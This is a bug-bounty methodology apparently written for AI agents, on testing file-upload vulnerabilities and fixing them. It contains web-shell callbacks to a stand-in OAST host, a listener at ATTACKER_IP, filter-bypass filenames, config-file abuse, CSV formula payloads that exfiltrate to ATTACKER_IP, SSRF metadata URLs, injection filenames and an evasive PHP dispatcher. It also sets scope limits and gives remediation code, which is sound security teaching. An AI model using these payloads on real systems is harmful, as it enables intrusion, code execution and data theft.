---
class: file-upload
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: CSV formula-injection consumer, FFmpeg playlist parser surface, filename-as-injection-string, proof-script evasion, four advisory-verified product CVEs, tool names — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (File upload vulnerabilities, web shell / Content-Type / extension-blacklist / obfuscation / path-traversal / race-condition / PUT sections; accessed 2026-12-02), OWASP File Upload Cheat Sheet (allowlisting, filename/signature validation, storage priorities, archive/AV guidance; accessed 2026-12-02), OWASP WSTG v4.2 §4.10.09 Test Upload of Malicious Files (accessed 2026-12-02), CWE-434 (accessed 2026-12-02), Apache mod_mime multiple-extension semantics (accessed 2026-12-02), PHP manual .user.ini / auto_prepend_file INI_PERDIR and null-byte history (accessed 2026-12-02), MDN X-Content-Type-Options nosniff (accessed 2026-12-02), Red Hat/ImageTragick CVE-2016-3714 delegate class (accessed 2026-12-02), Zip Slip research / Android zip-path-traversal guidance (accessed 2026-12-02); corpus: 68 writeup files (marker-gated; internal coverage ledger); supplement 1 2026-12-15: rewritten from aw-junaid/bug-bounty (File Upload + Webshell methodologies, File Upload + Webshells cheat sheets; MIT; accessed 2026-12-15) — additions-only, deltas verified against NVD and vendor advisories"
---

# File Upload Methodology

Companion overview: [[file-upload]]. Tools are named in prose; the tools
vault owns their reference pages. Ecosystem-specific pivots (per-runtime
web shells and process APIs, ImageMagick/Ghostscript delegate chains,
XML/XXE parser detail, the path-resolution mechanics of a traversal
filename) live in the corresponding units of the technology vault and
the sibling classes of this vault — this methodology owns the
class-generic path to them: accept, place, interpret, report.

## 1. The file-upload model in one page

The attacker supplies a file; a downstream consumer interprets it on
terms the attacker influenced. An accepted upload alone is not a
vulnerability — the feature is built to accept files. The finding is the
split between control and interpretation: the application validated the
name, type, content, size, or location by one set of rules, and a
different component (the web server's interpreter, a browser, a media
parser, an archive extractor) acts on the file by its own rules. Work
the chain in order: find the upload, find the consumer, store something
that survives validation, confirm the consumer interprets it, map what
that position buys, report the consequence — not the upload.

### Where the money is (triage priority)

| Rank | Consumer reached | What it establishes |
|---|---|---|
| 1 | Server interpreter runs the stored file | Server-side code execution (web shell) — name the interpreter and the request that triggered it |
| 2 | Server reads the stored file as its own config | `.htaccess` / `.user.ini` / `web.config` → execution without an executable upload |
| 3 | Media/doc parser processes the bytes | Second-order parser exploit, SSRF, or local file read (dispatch to the parser's unit) |
| 4 | Archive extractor writes entries | Zip Slip write-path traversal → overwrite a sensitive file |
| 5 | Browser renders the file from the app origin | Stored XSS against other users / admins |
| 6 | Filename chooses the save path | File placement / overwrite outside the intended directory |
| 7 | Stored but inert, no interpreting consumer | Weakest — a storage finding, not execution; report as such |

### Triage intake — answers that set the plan

Answer these before Phase 0; they decide which phases matter.

1. **What of the file do you control?** Full filename or extension only;
   the multipart `Content-Type` part header; the raw body bytes; the
   size. Each maps to a different filter and a different bypass family.
2. **Which consumer reads it, and when?** Served back to a browser;
   executed by an interpreter; processed by a worker; extracted;
   read as config. Synchronous (same request) or deferred (a later
   fetch, a background job, another user's view)?
3. **From what origin is it served, and at what path?** Same origin as
   the app (XSS-relevant) or a separate host/CDN; a predictable URL or a
   download handler that maps opaque IDs to files.
4. **What is already confirmed?** File stored / stored URL located /
   served back / interpreted. This sets the starting rung of Phase 1.

### Scope discipline (applies to every phase)

- Upload only benign proof files: a token-echoing script, a tagged
  image, a marker you can later read back. Do not stage a functional
  backdoor on a production host.
- Prove execution with a harmless command (`id`, a random token), stop
  at proof, and do not pivot into the host, other tenants, or data
  without separate written agreement.
- For stored XSS, fire an out-of-band beacon or an alert against your
  own test viewer — never against real users or staff.
- Treat overwrite/placement primitives as sensitive: demonstrate the
  write to a scratch path you created, not over a live config file.
- Delete proof artifacts you are permitted to delete, and tell the
  program what remains.

## Phase 0 — Find the upload and its consumer

### 0.1 Upload surfaces

Intercept every request shape that carries file bytes. Inventory:

```
multipart/form-data   Content-Disposition: form-data; name=…; filename="…"
base64 / data-URI     JSON or form fields holding encoded file bytes
PUT / WebDAV          raw body written to a path (send OPTIONS to find it)
GraphQL multipart     the graphql-multipart-request upload shape
URL import            "upload from URL" — the server fetches (SSRF overlap)
direct-to-storage     a pre-signed S3/GCS PUT the client uploads to directly
```

Feature lexicon that signals an upload home: `avatar`, `photo`, `image`,
`logo`, `attachment`, `document`, `file`, `import`, `restore`, `backup`,
`upload`, `media`, `profile`, `cv`/`resume`, `banner`, `icon`.

Per candidate, classify control granularity: full filename vs extension
only; whether the `Content-Type` part header is attacker-set; whether
the body is passed through, re-encoded, or parsed.

### 0.2 Find the consumer (the sink)

The upload response tells you almost nothing — find what reads the file:

- **Does it come back?** After upload, look for the stored URL in the
  response, in the rendered page, in an API record. Fetch it and record
  the response `Content-Type`, `Content-Disposition`, and the serving
  origin. Served inline from the app origin is the XSS precondition.
- **Is the path predictable?** Sequential IDs, original filename kept,
  timestamp names, or `uniqid()`-style names (brute-forceable) vs an
  opaque handler mapping IDs to internal filenames.
- **Is there processing?** A thumbnail, a format conversion, an EXIF
  read, a virus scan, a PDF/Office render — each is a parser that sees
  your bytes. A resized or re-encoded copy proves a library touched it.
- **Is it an archive?** A `.zip`/`.tar` that gets extracted server-side
  is a write-path primitive (0.4, Phase 2).
- **Is it config?** A "restore settings / import profile" feature whose
  file the server itself parses.

### 0.3 First 15 minutes checklist

- Enumerate every upload surface and its request shape.
- Classify control (filename / Content-Type / body / size) per surface.
- Upload one benign allowed file; locate the stored URL; record serving
  Content-Type, Content-Disposition, and origin.
- Note every secondary consumer (thumbnail, convert, scan, extract).
- Fingerprint the stack (server header, interpreter, framework) for
  known upload CVEs before testing generically.

### 0.4 Deferred and second-order consumers

Record the **write** and the **trigger** as two facts (the principal who
can place the file is often not the one who triggers interpretation):

- a web shell is placed by the upload, triggered by a later HTTP `GET`;
- an image payload is placed now, parsed by a worker on a queue;
- a stored-XSS file is placed by you, rendered in a victim's session;
- an archive is placed now, extracted by a scheduled job.

## Phase 1 — Confirm (the interpretation ladder)

Confirmation climbs rungs; do not skip. Each rung is a separate claim.

1. **Stored.** The bytes persist (a record, an ID, a success response
   referencing the file). Establishes storage only.
2. **Located.** You can address the stored file — a URL, a path, a
   handler ID. Establishes retrievability.
3. **Served / returned.** A request for it returns your bytes;
   record the `Content-Type`, whether sniffing is blocked, and the
   origin. Establishes a read channel.
4. **Interpreted.** The consumer acts on the file as code / markup /
   a parser input — the actual finding. Establishes the consequence.

### 1.1 Interpreted — the per-consumer proof

- **Server interpreter.** Upload a minimal token-echoing script in the
  target language and fetch it. PHP proof file:
  `<?php echo "7f3k9d-".(7*7); ?>` — the response body containing
  `7f3k9d-49` proves the interpreter ran (the arithmetic rules out a
  reflected string). Only then escalate to a command primitive (Phase 2).
- **Browser render (stored XSS).** Upload an `.html` or `.svg` carrying
  a beacon, open the stored URL, and confirm script execution in a
  browser — but only where step 3 showed it is served inline from the
  app origin without `nosniff`/attachment disposition.
- **Second-order parser (blind).** The parser itself is your oracle:
  an SVG/XML with an external entity, or a crafted media file aimed at
  a delegate-backed coder, fires an out-of-band callback *when the
  server parses it* (1.2). The callback is the confirmation that your
  bytes reached the parser.

### 1.2 OAST canary for blind and deferred paths

Generate an out-of-band canary (Burp Collaborator, or a standalone OAST
service such as Interactsh) and embed it where the consumer will act:

```
web shell (no output, egress ok):  <?php system("nslookup $(whoami).CANARY.oast.example"); ?>
SVG / XML parser (XXE overlap):    external entity → http://CANARY.oast.example/x
stored blind XSS:                  payload beacons to https://CANARY.oast.example/
archive extraction:                entry writes a marker; read it back via a known path
```

Interpret the interaction log:

- **Callback with your data label** (e.g. the `whoami` result as a
  subdomain) — establishes: the file was interpreted server-side and the
  payload executed in the expected context. Strongest blind signal.
- **Callback without a data label** (bare DNS/HTTP hit) — establishes:
  something fetched/resolved your canary. Does not yet establish *which*
  consumer, or that it ran in the context you assume; correlate with the
  upload and the triggering action.
- **No callback in the window** — not a clean bill of health: the file
  may be stored inert, the parser may lack egress, or the trigger never
  fired. Record it as not-observed, not as a negative for the surface.

### 1.3 No-OAST fallback

When OAST is blocked but direct HTTP egress works, point the payload at
a listener you control (`nc -lvnp 80`, or `python3 -m http.server 80` at
`http://ATTACKER_IP/`), using a per-candidate path so one log line
identifies the upload that fired. For a stored web shell with any output
channel, the inline token proof in 1.1 needs no egress at all.

### 1.4 Evidence discipline

Record per claim: the exact field and request that stored the file; the
located URL/path; the serving Content-Type and origin; the triggering
request or job; and the observed interpretation, with its alternative
explanations. Keep control (you supplied the bytes) separate from
interpretation (the consumer acted on them) separate from attribution
(the same file/request/job produced the observation). A stored file is
never by itself a finding; a 200 on upload is the beginning of the
investigation, not its end.

## Phase 2 — Map the capability per consumer

What the position buys depends entirely on which consumer you confirmed.

### 2.1 Server-side execution (web shell)

Identity ceiling first: a command primitive such as `id` / `whoami`
bounds every later claim. The exec identity (web-server user, worker
account) sets filesystem reach, credentials, and network policy — this
is where the file-upload finding becomes the command-execution class;
continue in that class and the runtime's tech-vault unit for the shell
mechanics. Two facts decide whether you even get here:

- **Interpreter mapping** — the server must map the stored extension to
  an interpreter. An unmapped script is usually served as source text
  (`text/plain`) — that is source disclosure, report it as such, not
  execution.
- **Execution-allowed location** — the upload directory may forbid
  execution while another directory permits it. A path-traversal save
  (2.5) or a second upload surface may place the file where it runs.

### 2.2 Config-file consumers

Where the server reads an uploaded file as its own configuration, no
executable extension is needed:

- **`.htaccess`** (Apache + `mod_php`, per-directory overrides on):
  `AddType application/x-httpd-php .xyz` or a `SetHandler` maps an
  innocuous extension to PHP; then upload `shell.xyz`.
- **`.user.ini`** (PHP-FPM / CGI-FastCGI SAPI): set
  `auto_prepend_file` (an `INI_PERDIR` directive) to a file you also
  uploaded, prepending it to every script in the directory. Allow for
  the default 300-second `user_ini.cache_ttl` before it takes effect.
- **`web.config`** (IIS): a handler/MIME mapping, or inline
  script-mapping, depending on the module set.

The uploaded config is inert; it reconfigures the consumer. This only
works where that directory accepts the config filename and the server
honors it — verify, do not assume.

### 2.3 Browser consumer (stored XSS)

Confirmed only when step-3 evidence shows the file served inline, from
the app origin, with sniffing not blocked. The payload home varies by
accepted type: `<script>` in `.html`; `<svg><script>…</script>` or an
`on*`/`foreignObject` construct in `.svg`; an HTML-sniffable body under
a lenient `Content-Type`. Impact is the xss class — the account/session
context of whoever views it (often staff reviewing uploads); this page
owns only the delivery. Serving origin is the whole fight: a separate
upload domain or a forced `Content-Disposition: attachment` defeats it.

### 2.4 Parser consumers (second-order)

A media/document library that processes the upload is a parser-exploit
surface reached by content, not name:

- **Image/media delegates** — a file whose magic routes it to a
  shell-backed coder (the ImageMagick delegate-command class) turns
  "process my avatar" into execution; the imagemagick unit of the tech
  vault owns the coder detail and policy hardening.
- **XML-based formats** (`.svg`, `.docx`, `.xlsx`, `.xml`) — an external
  entity reaches file read / SSRF; continue in this vault's xxe class.
- **Archive and nested formats** — see 2.6.

Your job here ends at delivering the crafted file to the parser and
evidencing that it was parsed; the exploit mechanics dispatch.

### 2.5 Filename as a path primitive

Where the save path is built from the attacker filename, a traversal
sequence (`../`, encoded variants, backslashes on Windows) relocates the
write — out of a no-execute upload directory into one that executes, or
onto a sensitive file to overwrite it. Classify honestly: a write you
can place and then execute is RCE; a write you can only place is a
placement/overwrite finding until a consumer is shown to read it.

### 2.6 Archive extractors (Zip Slip) and resource exhaustion

An archive extracted server-side without validating entry paths lets an
entry named `../../path/file` escape the extraction directory and
overwrite a chosen file — the write-path-traversal class; impact tracks
what you can overwrite (a served script, a config, an authorized-keys
file). Separately, compressed uploads are a DoS primitive: a
decompression bomb or an XML "billion laughs" body expands far beyond
its stored size — note it, do not detonate it on a production host.

## Phase 3 — Defeat the filter

Each defense fails at a specific disagreement between the validator and
the consumer. Confirm which defense is in play (Phase 1 differentials),
then target its seam.

| Defense in place | Disagreement that defeats it | Concrete probe (placeholders) |
|---|---|---|
| Extension blocklist | alternate extension mapped to the same interpreter | PHP `.phtml` `.php5` `.pht` `.phar`; ASP/.NET `.aspx` `.cer` `.asa` `.shtml`; Java `.jsp` `.jspx` |
| Extension blocklist | case-sensitive check, case-insensitive mapping | `shell.pHp` |
| Blocklist, ends-with assumption | Apache matches a *contained* extension | `shell.php.jpg` where `AddHandler` is used |
| Blocklist | trailing bytes stripped by the consumer, not the filter | `shell.php.` · `shell.php%20` · `shell.asp;.jpg` (IIS legacy) · `shell.php::$DATA` (NTFS ADS) |
| Blocklist, recursive stripping | re-insert the extension after one strip | `shell.p.phphp` → `shell.php` |
| Blocklist | null-byte truncation (old stacks only) | `shell.php%00.jpg` — verify the stack is old enough first |
| Extension allowlist | upload a config the server reads | `.htaccess` / `.user.ini` / `web.config` (2.2) |
| `Content-Type` part check | the header is attacker-set and trivially spoofed | set the multipart part to `Content-Type: image/png` |
| Magic-byte / signature check | prepend a valid signature; keep the payload after it | `GIF89a;<?php …?>` · a `FF D8 FF` JPEG header before the script |
| Image-validity / dimension check | a real image carrying the payload (polyglot / metadata) | a valid JPEG with code in an EXIF comment (polyglot) |
| Content sniffing not blocked | the browser infers HTML from content | an HTML-sniffable body served without `nosniff`/attachment |
| Client-side-only checks | there is no server-side check | submit the request directly, bypassing the JS form |

Combine families — the filter and the consumer only have to disagree
once (a spoofed `Content-Type` *and* a valid magic prefix *and* an
alternate extension in a single upload). Validate every value *after*
the server decodes it; a filter that checks before percent/charset
decoding sees a different string than the storage layer.

Record which families die: that map is the filter's signature and tells
you which primitives survive for escalation. A blocked upload, a WAF
rejection, and a stored-but-inert file are three different outcomes —
none of them means the sink is safe.

## Phase 4 — Report

### 4.1 Impact framing

Report the consequence the consumer produced, not the upload. State it
as a chain:

```
caller prerequisites → the file that survived validation → the consumer
that interpreted it → demonstrated consequence → unverified dependencies
```

A report that says "the application accepts arbitrary files" undersells
a finding that says "an authenticated user can store a `.phtml` that the
server executes, returning command output to any unauthenticated
visitor." Keep a demonstrated consequence separate from a stored file
that merely could have one: "stored but not shown to execute or render"
is a weaker, honest claim — do not inflate it to RCE without the
interpretation evidence from Phase 1.

Illustrative chains (format, not a scoring table):

- unauthenticated uploader → extension-blocklist bypass (`.phtml`) →
  server interpreter runs it → command output returned → critical
- authenticated low-priv uploader → `.svg` served inline same-origin →
  stored XSS in an admin's review panel → account takeover of staff →
  high
- any uploader → archive extracted without path checks → overwrite a
  served script → code execution on the next request → critical
- uploader → file stored, located, served as `text/plain`, no interpreter
  mapping → source/inert storage finding → low to informational

If the program wants CVSS, record both the score and the vector, and
distinguish impact on the vulnerable host from impact on the users or
systems the consequence reaches (a stored-XSS consumer attacks other
users; a web shell attacks the host).

### 4.2 Evidence to capture

- The exact upload request (field, filename, part `Content-Type`, body)
  that stored the surviving file.
- The located URL/path and the request that triggered interpretation.
- The response proving the consequence: command output and the token
  that rules out reflection; the beacon for XSS; the OAST interaction
  with its data label and correlation ID for blind/second-order; the
  overwritten/escaped path for an extractor.
- The serving `Content-Type`, sniffing headers, and origin for a browser
  consumer — these are load-bearing for a stored-XSS claim.
- For deferred paths, the write identity and the trigger identity as two
  facts.

### 4.3 Remediation (report-grade) — two designs

**Design A — deny interpretation.** Treat every upload as inert data the
server will never execute or render inline. Store outside the webroot
(or on a separate host/CDN); generate the stored name server-side (a
UUID), never reusing the attacker's filename or extension; serve through
a handler that sets `Content-Disposition: attachment` and
`X-Content-Type-Options: nosniff`, from an origin that is not the
application's; and ensure the storage directory is never mapped to an
interpreter and never honors per-directory config (`AllowOverride None`;
locked IIS handlers). This closes server execution, config-file abuse,
and same-origin XSS at once.

**Design B — when content must be accepted and rendered (images).**
Allowlist the minimal set of types by *verified content*, not by the
declared `Content-Type` or extension; re-encode the file through a known
decoder and write a fresh file with metadata stripped (this forces the
bytes through one parser and discards everything else — the defense that
neutralizes polyglots and most metadata payloads); keep the parsing
library current and sandboxed with resource and coder limits; enforce a
size limit, and for archives validate each entry's resolved path stays
inside the destination and bound the decompressed size. A re-encode is
strong precisely because a safe-looking file is not a safe-to-parse
file.

Both designs: validate after decoding the filename; reject traversal
sequences and reserved/colon characters; and remember that filter and
storage must agree on the final bytes. OWASP's File Upload Cheat Sheet
(allowlisting, content validation, storage segregation) and WSTG
§4.10.09 are the control-side references.

### 4.4 Code pairs

```python
# VULNERABLE — trusts the extension and the declared type; serves inline
# from the app origin under the attacker's own filename.
import os
from flask import Flask, request
app = Flask(__name__)
BLOCKLIST = {".php", ".phtml"}                 # blocklist, ends-with assumption

@app.route("/upload", methods=["POST"])
def upload():
    f = request.files["file"]
    name = f.filename                          # attacker-controlled
    if os.path.splitext(name)[1].lower() in BLOCKLIST:
        return "bad type", 400                 # .php5/.pht/.phar/.htaccess sail through
    f.save(os.path.join("/var/www/html/uploads", name))  # inside webroot, may execute
    return "ok"
```

```python
# DESIGN A — inert storage: server-generated name, outside webroot,
# served only through a download handler that forbids interpretation.
import uuid, pathlib
from flask import Flask, request, send_file, abort
app = Flask(__name__)
STORE = pathlib.Path("/srv/uploads")           # outside the webroot, no interpreter

@app.route("/upload", methods=["POST"])
def upload():
    f = request.files["file"]
    if request.content_length and request.content_length > 5_000_000:
        abort(413)
    file_id = uuid.uuid4().hex                  # server-owned name; attacker name discarded
    (STORE / file_id).write_bytes(f.read())     # validate/re-encode content separately (Design B)
    return {"id": file_id}

@app.route("/file/<file_id>")
def serve(file_id):
    if not file_id.isalnum():                   # opaque id, no path from user input
        abort(400)
    path = STORE / file_id
    if not path.is_file():
        abort(404)
    resp = send_file(path, mimetype="application/octet-stream",
                     as_attachment=True, download_name=file_id)
    resp.headers["X-Content-Type-Options"] = "nosniff"
    return resp
```

Design B (content acceptance) is a pipeline, not a snippet: verify the
type from the decoded bytes against a minimal allowlist, re-encode
through a current, sandboxed library writing a fresh stripped file, and
— for archives — validate each entry's resolved destination and bound
the expanded size before writing. A resolve-then-trust check on the
declared type does not bind what the parser does; validate the content,
and deny interpretation by construction (Design A) wherever rendering is
not actually required.

## Appendix — tool mapping (tools vault owns the pages)

- **Burp Repeater / Intruder** — edit and resend the multipart upload;
  iterate the extension, part `Content-Type`, and magic-byte families at
  defined positions; the default manual kit for Phase 3.
- **Burp Collaborator / Interactsh** — OAST confirmation for blind web
  shells, stored (blind) XSS, and second-order parser callbacks;
  retain the correlation ID, timestamp, and data label.
- **ExifTool** — write a payload into image metadata to build a polyglot
  that survives a signature or dimension check.
- **Upload-focused scanners / fuzzers** (e.g. upload bypass fuzzers that
  permute extension, Content-Type, and signature) — vocabulary and
  permutation aids; a stored file is not a finding until a consumer is
  shown to interpret it.
- **netcat / python http.server** — plain listener canaries where OAST
  is blocked but HTTP egress works.

## References

- PortSwigger Web Security Academy — File upload vulnerabilities (web
  shells, Content-Type bypass, extension blocklist bypass, obfuscation,
  `.htaccess`/`web.config` override, polyglots, path traversal, race
  conditions, PUT) — accessed 2026-12-02.
- OWASP File Upload Cheat Sheet (allowlisting over blocklisting, content
  and filename validation, signature-check limits, storage priorities,
  archive/antivirus guidance, NTFS ADS/colon rejection) — accessed
  2026-12-02.
- OWASP Web Security Testing Guide v4.2 §4.10.09, Test Upload of
  Malicious Files (extension and double-extension test cases) — accessed
  2026-12-02.
- CWE-434, Unrestricted Upload of File with Dangerous Type (Apache
  inner-extension processing note) — accessed 2026-12-02.
- Apache HTTP Server `mod_mime` documentation — multiple-extension /
  handler-matching semantics — accessed 2026-12-02.
- PHP manual — per-directory `.user.ini` (CGI/FastCGI SAPI only,
  `INI_PERDIR`/`INI_USER`, `auto_prepend_file`, `user_ini.cache_ttl`
  default 300s) and the historical null-byte filename behavior —
  accessed 2026-12-02.
- MDN — `X-Content-Type-Options: nosniff` (preventing user-uploaded
  content from being interpreted as HTML) — accessed 2026-12-02.
- Red Hat / ImageTragick, CVE-2016-3714 (ImageMagick delegate-command
  class; format chosen by file magic) — accessed 2026-12-02.
- Zip Slip research and Android zip-path-traversal guidance
  (entry-name traversal on extraction; validate resolved paths) —
  accessed 2026-12-02.

## Supplement (2026-12-15) — additions from third-party upload and webshell sources

Source: aw-junaid/bug-bounty (File Upload Vulnerabilities and Webshell
methodologies plus the File Upload and Webshells cheat sheets; MIT;
accessed 2026-12-15), rewritten to vault conventions. Diff verdict: the
bulk of both sources maps to existing coverage — client-side-only
checks, `Content-Type` spoofing, extension blocklist/allowlist bypass
families, magic-byte prefixes and polyglots, null-byte and traversal
filenames, `.htaccess`/`.user.ini`/`web.config` config consumers, Zip
Slip, SVG XSS/XXE dispatch, the ImageTragick delegate class, the
interpretation ladder, and both remediation designs; only the deltas
below survive. Per-runtime webshell mechanics (ASP.NET/JSP/CGI shells
and persistence frameworks) stay in the technology vault's units per
the standing boundary; the sources' product and lab chains (phpMyAdmin
setup, WebDAV against lab hosts, the SharePoint ToolShell campaign)
and their exploitation statistics were excluded. CVE facts verified
against NVD/vendor advisories 2026-12-15.

### A workstation consumer — CSV formula injection

Where an uploaded (or later re-exported) CSV is opened by staff in a
spreadsheet application, cell values beginning with `=`, `+`, `-`, or
`@` are evaluated as formulas: the interpreting consumer is the
reviewer's workstation, a consumer family beyond the browser and parser
rows of Phase 2. Payload family: DDE command execution
(`=cmd|'/C calc'!A0`-shapes), and clickable out-of-band exfiltration
(`=HYPERLINK` with an ATTACKER_IP collector concatenated with
referenced cells). Report it as client-side code execution against
whoever opens the file — the upload surface only delivers. Control
side: neutralize leading formula characters at import/export and
disable automatic external-content evaluation.

### Media-transcode consumers (FFmpeg-class)

Where uploads are transcoded, probed, or thumbnailed by FFmpeg-class
tooling, playlist-bearing media is a parser surface: an HLS/m3u8-style
playlist — delivered as a media file or crafted inside an AVI/MKV —
whose segment URIs point at `http://169.254.169.254/...` or internal
hosts turns process-my-video into SSRF and local file read. Same
second-order shape as 2.4: deliver the crafted file, then evidence the
fetch out-of-band.

### The filename as a non-path injection string

2.5 treats the filename as a path primitive; the same stored string is
also an injection payload for whatever context consumes it next:

- **Stored filename into SQL** — where the original filename is
  persisted and later interpolated into queries, probe names such as
  `'sleep(10)-- -.jpg` are time-based SQL injection carriers; dispatch
  to the injection class — the upload is only the delivery.
- **Filename into a shell pipeline** — where processing shells out
  (image/video conversion, archive extraction) with the filename
  interpolated, `; sleep 10;`-shaped names probe command injection.
  Confirm the interpolation actually occurs (distinct error, timing
  delta) before claiming the class.

### Proof-script evasion (signature-scanning WAF/AV on the bytes)

Where a WAF or antivirus blocks the uploaded content rather than the
request, the minimal token-echo proof survives as an indirect
dispatcher — a one-liner resolving the function at request time from a
parameter (a PHP `$_GET['f']($_GET['a'])` form, proven with
`?f=system&a=id`-style values against a test identity) or building the
name through XOR/variable-variable construction, so no dangerous
identifier appears in the stored bytes. The Phase 0 scope discipline
still binds: a proof artifact, removed after evidence, never a
functional backdoor.

### Class instances in product history (advisory-verified 2026-12-15)

- **Postiz before 2.21.6, CVE-2026-40487** — upload validation trusted
  the declared MIME type: an SVG uploaded with a spoofed part
  `Content-Type` kept its extension and was served as `image/svg+xml`
  from the application origin, executing script in victims' sessions
  (stored XSS). The Phase 3 `Content-Type` row and the 2.3 serving
  conditions compressed into one chain.
- **Ninja Forms File Uploads through 3.3.26, CVE-2026-0740** (fully
  fixed in 3.3.27) — the WordPress plugin validated the *source*
  filename of the upload but not the *destination* filename written by
  the move operation, so extension checks and traversal in the stored
  name both survived: an unauthenticated arbitrary upload, RCE-capable.
  Gate the name actually written, not the name received.
- **Melis Platform melis-cms-slider before 5.3.1, CVE-2025-10353** —
  unauthenticated upload through the `mcsdetail_img` form field; the
  advisory weakness class is CWE-43, trailing-dot path equivalence
  (`filename....`-shapes) — the suffix-defeat family of Phase 3 at
  product scale, ending in RCE.
- **BoidCMS before 2.1.3, CVE-2026-39387** — an authenticated upload
  of PHP disguised as image data, then an include-path parameter (`tpl`
  passed directly into `require_once`) that traverses to the stored
  file: the write/trigger pair of 0.4 delivered by one product's
  template feature.

### Appendix addition

- **fuxploider / upload_bypass** — concrete representatives of the
  appendix's upload-scanner family: permute extension, `Content-Type`,
  and signature against a target surface and report which combination
  survived. Their output is a candidate list for the interpretation
  ladder, not a finding.
